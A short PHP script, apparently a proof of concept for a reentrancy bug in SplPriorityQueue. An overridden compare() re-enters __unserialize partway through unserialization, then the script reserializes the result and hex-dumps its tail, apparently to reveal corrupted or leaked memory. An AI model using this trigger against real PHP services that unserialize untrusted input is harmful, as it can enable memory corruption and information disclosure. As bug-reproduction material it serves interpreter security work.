<?php
class ReentrantPriorityQueue extends SplPriorityQueue {
    public static array $state;
    public static bool $armed = false;

    public function compare(mixed $priority1 = null, mixed $priority2 = null): int {
        if (self::$armed && $this->count() === 63) {
            self::$armed = false;
            $this->__unserialize(self::$state);
            echo "NESTED_UNSERIALIZE_RETURNED count=", $this->count(), "\n";
        }
        return 0;
    }
}

$nestedSeed = new SplPriorityQueue();
$nestedSeed->insert("nested", 1);
ReentrantPriorityQueue::$state = $nestedSeed->__serialize();

$seed = new ReentrantPriorityQueue();
for ($i = 0; $i < 64; $i++) {
    $seed->insert("item-$i", $i);
}
$payload = serialize($seed);

ReentrantPriorityQueue::$armed = true;
$q = unserialize($payload);
echo "COUNT_AFTER_UNSERIALIZE=", $q->count(), "\n";

$serialized = serialize($q);
echo "SERIALIZED_LENGTH=", strlen($serialized), "\n";
echo "SERIALIZED_TAIL_HEX=", bin2hex(substr($serialized, -160)), "\n";

try {
    $copy = unserialize($serialized);
    echo "ROUNDTRIP_COUNT=", $copy->count(), "\n";
    echo "ROUNDTRIP_TOP=";
    var_dump($copy->top());
} catch (Throwable $e) {
    echo "ROUNDTRIP_EXCEPTION=", $e::class, ":", $e->getMessage(), "\n";
}
